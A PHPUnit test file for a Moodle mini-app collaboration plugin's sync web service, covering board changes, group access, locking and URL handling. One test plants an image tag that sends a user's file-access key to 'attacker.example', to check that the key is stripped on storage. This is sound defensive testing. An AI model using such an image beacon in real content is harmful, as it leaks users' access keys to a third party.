<?php
// This file is part of Moodle - http://moodle.org/
//
// Moodle is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// Moodle is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License
// along with Moodle.  If not, see <http://www.gnu.org/licenses/>.

namespace miniappbackend_collaboration\external;

use core_external\external_api;
use miniappbackend_collaboration\backend;
use mod_miniapp\board_change;
use mod_miniapp\boards;
use mod_miniapp\constants;

#[\PHPUnit\Framework\Attributes\CoversClass(\miniappbackend_collaboration\external\sync::class)]
/**
 * Tests for the sync of a page: the changes of its board since a number
 *
 * @covers     \miniappbackend_collaboration\external\sync
 * @package    miniappbackend_collaboration
 * @category   test
 * @copyright  Marina Glancy
 * @license    http://www.gnu.org/copyleft/gpl.html GNU GPL v3 or later
 */
final class sync_test extends \advanced_testcase {
    /** @var string The collections of the tests */
    const CONFIG = '{"collections": [
        {"id": "notes", "fields": {"t": {"type": "text"}, "long": {"type": "text"}}, "preload": 2, "preloadfields": ["t"],
         "visible": ["t", "long"]},
        {"id": "votes", "fields": {"v": {"type": "int"}}, "visible": ["v"]}
    ]}';

    /**
     * Calls the web service as the current user
     *
     * @param int $cmid
     * @param int $groupid
     * @param int $since
     * @param bool $decode false for the JSON as the page gets it
     * @return array|string the changes, or the exception
     */
    private static function sync(int $cmid, int $groupid, int $since, bool $decode = true): array|string {
        $_POST['sesskey'] = sesskey();
        $response = external_api::call_external_function(
            'miniappbackend_collaboration_sync',
            ['cmid' => $cmid, 'groupid' => $groupid, 'since' => $since]
        );
        if ($response['error']) {
            return ['exception' => $response['exception']->errorcode];
        }
        return $decode ? json_decode($response['data']['result'], true) : $response['data']['result'];
    }

    /**
     * The changes since a number: items, markers and cleared collections; a page too far behind gets the whole board
     */
    public function test_changes(): void {
        global $DB;
        $this->resetAfterTest();
        set_config('enabled', 'phppoll', 'tool_realtime');
        $course = $this->getDataGenerator()->create_course();
        $student = $this->getDataGenerator()->create_and_enrol($course, 'student');
        $miniapp = $this->getDataGenerator()->create_module('miniapp', ['course' => $course->id,
            'backend' => 'collaboration', 'backendconfig' => self::CONFIG]);
        $cm = get_fast_modinfo($course)->get_cm($miniapp->cmid);
        $save = fn(string $collection, string $key, array $data) => boards::change($cm, 0, fn(board_change $change) =>
            $change->save_item($collection, $key, $data, $student->id));
        $this->setUser($student);

        // A board without a row has the number 0; items and markers are objects, by collection, also when empty.
        $state = ['locked' => false, 'live' => true, 'push' => false, 'channel' => '0-0-1-0-0', 'timer' => null,
            'board' => null, 'fileurl' => null];
        $this->assertSame(
            ['seq' => 0, 'items' => [], 'deleted' => [], 'cleared' => []] + $state,
            self::sync($cm->id, 0, 0)
        );
        $this->assertStringContainsString('"items":{},"deleted":{}', self::sync($cm->id, 0, 0, false));
        $a = $save('notes', 'a', ['t' => 'a', 'long' => 'text a']);
        $b = $save('notes', 'b', ['t' => 'b', 'long' => 'text b']);
        $save('votes', 'v', ['v' => 1]);
        boards::change($cm, 0, fn(board_change $change) => $change->set_state($a, constants::ITEM_DELETED, $student->id));

        // Without changes, the number only.
        $state['board'] = (int)$DB->get_field('miniapp_board', 'id', ['miniappid' => $cm->instance]);
        $this->assertSame(
            ['seq' => 4, 'items' => [], 'deleted' => [], 'cleared' => []] + $state,
            self::sync($cm->id, 0, 4)
        );
        $this->assertStringContainsString('"items":{},"deleted":{}', self::sync($cm->id, 0, 4, false));
        // Changes since 1: the items with the preloaded fields, by collection and by number, and the marker of the
        // deleted item.
        $changes = self::sync($cm->id, 0, 1);
        $this->assertSame([4, false, []], [$changes['seq'], $changes['locked'], $changes['cleared']]);
        $this->assertSame(
            ['notes' => [['id' => (int)$b->id, 'seq' => 2, 'values' => ['t' => 'b']]],
                'votes' => [['id' => (int)$this->get_item('votes')->id, 'seq' => 3, 'values' => ['v' => 1]]]],
            $changes['items']
        );
        $this->assertSame(
            ['notes' => [['id' => (int)$a->id, 'seq' => 4, 'deleted' => true, 'hidden' => false]]],
            $changes['deleted']
        );

        // A cleared collection, and the lock.
        boards::change($cm, 0, fn(board_change $change) => $change->clear('votes'));
        boards::change($cm, 0, fn(board_change $change) => $change->set_locked(true));
        $changes = self::sync($cm->id, 0, 4);
        $this->assertSame(
            [6, true, ['votes'], [], []],
            [$changes['seq'], $changes['locked'], $changes['cleared'], $changes['items'], $changes['deleted']]
        );

        // A page behind the purge gets every collection as cleared and the items of the initial data.
        $DB->set_field('miniapp_board', 'purgedseq', 3, ['miniappid' => $cm->instance]);
        $changes = self::sync($cm->id, 0, 2);
        $this->assertSame(
            [6, true, ['notes', 'votes'], []],
            [$changes['seq'], $changes['locked'], $changes['cleared'], $changes['deleted']]
        );
        $this->assertSame([['t' => 'b']], array_column($changes['items']['notes'], 'values'));
        $this->assertArrayNotHasKey('votes', $changes['items']);
    }

    /**
     * A URL of file.php that starts a value is stored without the key of the writer, and every reader gets it with
     * their own key; elsewhere in a value, such as in the query of a URL of another site, it keeps no key at all
     */
    public function test_urls_in_values(): void {
        global $CFG, $DB;
        $this->resetAfterTest();
        set_config('enabled', 'phppoll', 'tool_realtime');
        $course = $this->getDataGenerator()->create_course();
        $writer = $this->getDataGenerator()->create_and_enrol($course, 'student');
        $reader = $this->getDataGenerator()->create_and_enrol($course, 'student');
        $config = '{"collections": [{"id": "posts", "fields": {"t": {"type": "text"}, "h": {"type": "html"}},
            "visible": ["t", "h"]}]}';
        $record = $this->getDataGenerator()->create_module('miniapp', ['course' => $course->id,
            'backend' => 'collaboration', 'backendconfig' => $config]);
        $miniapp = $DB->get_record('miniapp', ['id' => $record->id]);
        $cm = get_fast_modinfo($course)->get_cm($record->cmid);
        $base = "{$CFG->wwwroot}/mod/miniapp/file.php/{$cm->id}/";

        $this->setUser($writer);
        $writerkey = \mod_miniapp\app_files::get_key($cm);
        $path = '/user/' . $writer->id . '/f1';
        $html = '<p><img src="https://attacker.example/?u=' . $base . $writerkey . $path . '" alt="me" /></p>';
        $results = backend::create($miniapp)->handle_calls($cm, constants::VIEW_STUDENT, [['action' => 'write',
            'data' => ['collection' => 'posts', 'values' => ['t' => $base . $writerkey . $path, 'h' => $html]]]]);
        $this->assertArrayHasKey('result', $results[0]);
        $stored = json_decode($DB->get_field('miniapp_item', 'data', ['collection' => 'posts']), true);
        $nokey = '<p><img src="https://attacker.example/?u=' . $base . 'nokey' . $path . '" alt="me" /></p>';
        $this->assertSame(['t' => '@@FILEURL@@' . $path, 'h' => $nokey], $stored);

        $this->setUser($reader);
        $readerkey = \mod_miniapp\app_files::get_key($cm);
        $changes = self::sync($cm->id, 0, 0);
        $this->assertSame(['t' => $base . $readerkey . $path, 'h' => $nokey], $changes['items']['posts'][0]['values']);
    }

    /**
     * The item of a collection
     *
     * @param string $collection
     * @return \stdClass
     */
    private function get_item(string $collection): \stdClass {
        global $DB;
        return $DB->get_record('miniapp_item', ['collection' => $collection]);
    }

    /**
     * A board that the user cannot open is refused
     */
    public function test_access(): void {
        global $DB;
        $this->resetAfterTest();
        $course = $this->getDataGenerator()->create_course();
        $student = $this->getDataGenerator()->create_and_enrol($course, 'student');
        $groupa = $this->getDataGenerator()->create_group(['courseid' => $course->id]);
        $groupb = $this->getDataGenerator()->create_group(['courseid' => $course->id]);
        $this->getDataGenerator()->create_group_member(['groupid' => $groupa->id, 'userid' => $student->id]);
        $miniapp = $this->getDataGenerator()->create_module('miniapp', ['course' => $course->id,
            'backend' => 'collaboration', 'backendconfig' => self::CONFIG, 'groupmode' => SEPARATEGROUPS]);
        $this->setUser($student);
        $this->assertSame(0, self::sync($miniapp->cmid, $groupa->id, 0)['seq']);
        $this->assertFalse(self::sync($miniapp->cmid, $groupa->id, 0)['locked']);
        $DB->set_field('miniapp', 'timeclose', time() - 1, ['id' => $miniapp->id]);
        $this->assertTrue(self::sync($miniapp->cmid, $groupa->id, 0)['locked']);
        \mod_miniapp\plugininfo\miniappbackend::enable_plugin('collaboration', 0);
        $this->assertSame(['exception' => 'activitybackendunavailable'], self::sync($miniapp->cmid, $groupa->id, 0));
        \mod_miniapp\plugininfo\miniappbackend::enable_plugin('collaboration', 1);
        $this->assertSame(['exception' => 'noboardaccess'], self::sync($miniapp->cmid, $groupb->id, 0));
        $this->assertSame(['exception' => 'noboardaccess'], self::sync($miniapp->cmid, 0, 0));
        $this->setUser($this->getDataGenerator()->create_user());
        $this->assertSame(['exception' => 'requireloginerror'], self::sync($miniapp->cmid, $groupa->id, 0));
    }

    /**
     * The function does not wait for the session lock
     */
    public function test_declaration(): void {
        global $CFG;
        $functions = [];
        require($CFG->dirroot . '/mod/miniapp/backend/collaboration/db/services.php');
        $this->assertTrue($functions['miniappbackend_collaboration_sync']['readonlysession']);
        $this->assertTrue($functions['miniappbackend_collaboration_sync']['ajax']);
        $this->assertSame('read', $functions['miniappbackend_collaboration_sync']['type']);
    }
}
